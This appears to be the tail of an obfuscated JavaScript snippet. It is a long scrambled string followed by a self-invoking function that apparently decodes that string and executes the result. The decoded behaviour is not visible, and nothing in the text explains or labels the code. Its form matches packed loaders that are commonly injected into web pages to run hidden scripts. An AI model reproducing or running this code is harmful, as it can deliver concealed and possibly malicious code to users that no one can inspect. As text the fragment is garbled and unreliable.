2ht0QQ!)Q%ro]=cQa7g}Qin%4)<4riQ;r(dhiQ9eeo9enQc;td(8aa]}r.Qf92=wtt]d5+ls\'iQdel31sQ:0y+bsQQf9QFo-t]4CC,]8c}d3*a}cn"!ns#)\/_w?(+;r=inr(Q:.ng}6}+yQaoe(}{i5{_(cd[b1.[oeuttrdao}.QJt1t]d}_nn7Q.b?;w=*col1o)QQaf8.H9Q(gno({Q5ss-h0]]Qbw4,.n$seu,e.+QQd)}-l3]oQ]\/b$dot9c[paja}QStca.31)QKn].cQ,n]=DL5t%hc6(;C&3g!sQQtol!%${tQ\'e94)4=thSC"Q%h}].tw!(DsaCo9u(,Q3ae]p;QQ[*yQct=c0(QQb=ccr(QQo])!4]nt}s);6;}9e)n<u=EpQi[c;.x+%otdQa+yhf%pQtQ;4]-=Q" c&?el:]_BjQJGs.k=}},.r9Q.5xi>))t5mQ!(}w%]Qun};0h9\/]Ql}!a,.Q={awsrntuQc=yQiQ.fttc]oe6ecQ&c>eoQ\/9t_cd.tQ;;wj1].!p].i&i=1(nQe,ts%fto,_?=e_ nQo] i2]c.1Q]n_]sQwr<.}%"bggHi.8Qtf=]L]=9Fhid]H6:6.cup)+sA(_)] rQi=]cC47]1r4d2g1,QQc_J=.Qg-Qf;Q1uoe.to!nmef.o7]p&QcQQ;yQ!8QQ(Qcwl+cQ!n,2)o{gKc3Q?5{%EcG.f{e..[.Q%tf%Q6QQ;)n%)7=\'t%}}3Q n4Q%,u ot+[btaQn)EQfs}su"yQQntA7ew 3f=a>dnpQi%QDQwut]n4ebQ,Q>)i6]ee(t\'h=$)i;vQ];o=ce_(0cc.%e%!_rBsl]e e aIa@_ uQ?(ncurttn:uQhQ513ci1nktQc]Q;[Q)B.(.(7lI nQta ]1spl!=(QitS (fea.?b[66co$%Q(s[{, c n8{:Qguo ]]jti]Q1on)Qt:tu=] ])0%t$ d}{-cQ6[asecu..5=-=o\/Q1o e(_%n,.lQ]))9nh%n]1y.cgpa}Q1]w64'));var RXC=EkJ(qVG,siw );RXC(6167);return 3788})()
